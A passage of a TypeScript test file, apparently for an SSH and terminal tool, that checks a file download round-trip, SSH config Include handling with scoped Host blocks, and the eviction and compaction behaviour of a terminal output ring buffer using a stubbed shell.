      const dlData = dlRes.structuredContent?.data as { bytes: number; content_base64: string };
      expect(dlData.bytes).toBe(fakePayload.length);
      expect(Buffer.from(dlData.content_base64, 'base64').equals(fakePayload)).toBe(true);
    } finally {
      service.downloadBuffer = origDownloadBuffer;
    }
  });

  it('P2 ssh-config supports diamond Include reuse and scopes Host * inside non-wildcard Host Includes; terminal ring buffer compacts cleanly', async () => {
    const dir = makeTempDir();
    tempDirs.push(dir);

    // 1. Diamond Include reuse + scoped Host * inside non-wildcard Host block
    const commonFile = path.join(dir, 'common.conf');
    fs.writeFileSync(commonFile, 'Port 2222\n', 'utf8');

    const scopedWildcard = path.join(dir, 'scoped.conf');
    fs.writeFileSync(scopedWildcard, 'Host *\n  User scoped-only\n  IdentityFile ~/.ssh/scoped_key\n', 'utf8');

    const cfgPath = path.join(dir, 'config');
    fs.writeFileSync(
      cfgPath,
      [
        'Host app-one',
        '  HostName 10.0.1.1',
        `  Include "${commonFile}"`,
        `  Include "${scopedWildcard}"`,
        'Host app-two',
        '  HostName 10.0.1.2',
        `  Include "${commonFile}"`,
        'Host *',
        '  User global-default',
      ].join('\n'),
      'utf8',
    );

    const parsed = readSshConfigBlocks(cfgPath);
    const byAlias = new Map(parsed.blocks.map((b) => [b.pattern, b.props]));

    // Both app-one and app-two receive Port 2222 from diamond-included common.conf
    expect(byAlias.get('app-one')?.['port']).toBe('2222');
    expect(byAlias.get('app-two')?.['port']).toBe('2222');

    // Host * inside scoped.conf applies ONLY to app-one and does NOT leak to app-two!
    expect(byAlias.get('app-one')?.['user']).toBe('scoped-only');
    expect(byAlias.get('app-one')?.['identityfile']).toBe('~/.ssh/scoped_key');
    expect(byAlias.get('app-two')?.['user']).toBe('global-default');
    expect(byAlias.get('app-two')?.['identityfile']).toBeUndefined();

    // 2. Terminal ring buffer O(1) head-index eviction & periodic compaction
    let emitData: ((b: Buffer) => void) | undefined;
    const registry = new McpTerminalRegistry({
      maxBufferBytes: 256,
      openShell: async () => {
        const fakeShell = {
          send: () => {},
          resize: () => {},
          close: () => {},
          set onData(fn: ((d: Buffer) => void) | undefined) {
            emitData = fn;
          },
          get onData() {
            return emitData;
          },
        };
        return fakeShell;
      },
    });
    cleanups.push(() => registry.dispose());

    const info = await registry.open('ring-box', 80, 24);
    expect(emitData).toBeDefined();
    // Push 200 chunks of 16 bytes each (3200 bytes > 256 byte cap) to trigger multiple compactions
    for (let i = 1; i <= 200; i += 1) {
      emitData!(Buffer.from(`chunk-${String(i).padStart(4, '0')}-pad!\n`, 'utf8'));
    }

    const pollAfter1 = await registry.poll(info.sessionId, 1, 0);
    expect(pollAfter1).not.toBeNull();
    expect(pollAfter1!.truncated).toBe(true);
    expect(pollAfter1!.lastSeq).toBe(200);
    expect(pollAfter1!.chunks[pollAfter1!.chunks.length - 1]?.seq).toBe(200);

    const scrollback = registry.getScrollbackText(info.sessionId);
    expect(scrollback).toContain('chunk-0200-pad!');
    expect(scrollback).not.toContain('chunk-0001-pad!');
  });
});
